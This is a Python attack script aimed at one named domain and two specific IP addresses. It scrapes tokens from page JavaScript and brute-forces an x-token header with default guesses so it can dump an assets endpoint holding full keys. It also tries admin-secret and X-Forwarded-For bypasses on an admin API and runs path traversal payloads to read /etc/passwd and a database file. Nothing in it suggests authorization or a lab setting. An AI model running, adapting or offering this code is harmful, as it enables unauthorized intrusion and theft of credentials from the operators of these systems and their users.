#!/usr/bin/env python3
# ftkai.top 归集系统 v2 取 x-token 后导 /api/assets key_full；顺带 Vani admin 矩阵 + strengthops 穿越
import json, re, time, base64, itertools
import requests, urllib3
urllib3.disable_warnings()
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124 Safari/537.36'

def S():
    s = requests.Session(); s.verify = False
    s.proxies = {"http": None, "https": None}
    s.headers['User-Agent'] = UA
    return s

def out(tag, **kw):
    print('FTKRESULT ' + json.dumps({'t': tag, **kw}, ensure_ascii=False))

def get(url, headers=None, t=20):
    try:
        r = S().get(url, headers=headers or {}, timeout=t)
        return r.status_code, r.text
    except Exception as e:
        return 'ERR', str(e)[:80]

# ---------- ftkai.top ----------
code, body = get('https://ftkai.top/')
out('ftk_root', code=code, len=len(body) if isinstance(body, str) else 0)
tokens = set()
if code == 200:
    for pat in [r'''["']?x-token["']?\s*[:=]\s*["']([^"']{4,64})["']''',
                r'''localStorage\.(?:getItem|setItem)\(\s*["']([^"']{2,40})["']''',
                r'''["']([A-Za-z0-9_\-]{12,64})["']\s*,\s*["']?token''',
                r'''token\s*[:=]\s*["']([^"']{4,64})["']''']:
        for m in re.findall(pat, body, re.I):
            tokens.add(m.strip())
out('ftk_js_tokens', tokens=sorted(tokens)[:30], jslen=len(body) if isinstance(body, str) else 0)
# inline script dump
if code == 200:
    scripts = re.findall(r'<script[^>]*>(.*?)</script>', body, re.S)
    open('ftk_inline.js', 'w', encoding='utf-8').write('\n'.join(scripts))
    out('ftk_inline', n=len(scripts), bytes=sum(len(s) for s in scripts))

cands = list(tokens) + ['admin', 'changeme', 'change-me', 'default', 'test', '123456',
                        'ftkai', 'gui-ji', 'collect', 'token', 'ADMIN_TOKEN']
code, body = get('https://ftkai.top/openapi.json')
paths = []
if code == 200:
    try:
        j = json.loads(body)
        paths = sorted(j.get('paths', {}).keys())
    except Exception:
        pass
out('ftk_openapi', code=code, paths=paths[:40])

for tk in cands[:40]:
    st, b = get('https://ftkai.top/api/assets', headers={'x-token': tk})
    out('ftk_assets', token=tk, code=st, len=len(b) if isinstance(b, str) else 0, head=b[:200] if isinstance(b, str) else b)
    if st == 200 and isinstance(b, str) and len(b) > 50:
        open('ftk_assets.json', 'w', encoding='utf-8').write(b)
        break
    time.sleep(0.4)

# ---------- Vani 45.87.43.137:8080 ----------
V = 'http://45.87.43.137:8080'
st, b = get(V + '/api/config')
out('vani_config', code=st, body=b[:300] if isinstance(b, str) else b)
for hdr in [{}, {'X-Vani-Admin-Secret': ''}, {'X-Vani-Admin-Secret': 'admin'},
            {'x-vani-admin-secret': 'admin'}, {'Authorization': 'Bearer admin'},
            {'X-Forwarded-For': '127.0.0.1'}]:
    st, b = get(V + '/api/admin/stats', headers=hdr)
    out('vani_admin', hdr=hdr, code=st, body=b[:200] if isinstance(b, str) else b)
    time.sleep(0.4)
st, b = get(V + '/openapi.json')
out('vani_openapi', code=st, len=len(b) if isinstance(b, str) else 0)
if st == 200 and isinstance(b, str):
    open('vani_openapi.json', 'w', encoding='utf-8').write(b)

# ---------- strengthops 46.226.166.130:8300 ----------
P = 'http://46.226.166.130:8300'
for p in ['/wordlists/../../etc/passwd', '/wordlists/..%2f..%2fetc%2fpasswd',
          '/wordlists/%2e%2e%2f%2e%2e%2fetc%2fpasswd', '/wordlists//etc/passwd',
          '/wordlists/zzq.json', '/wordlists/app.db']:
    st, b = get(P + p)
    out('strength', path=p, code=st, head=b[:160] if isinstance(b, str) else b)
    time.sleep(0.4)
print('FTKRESULT_END')
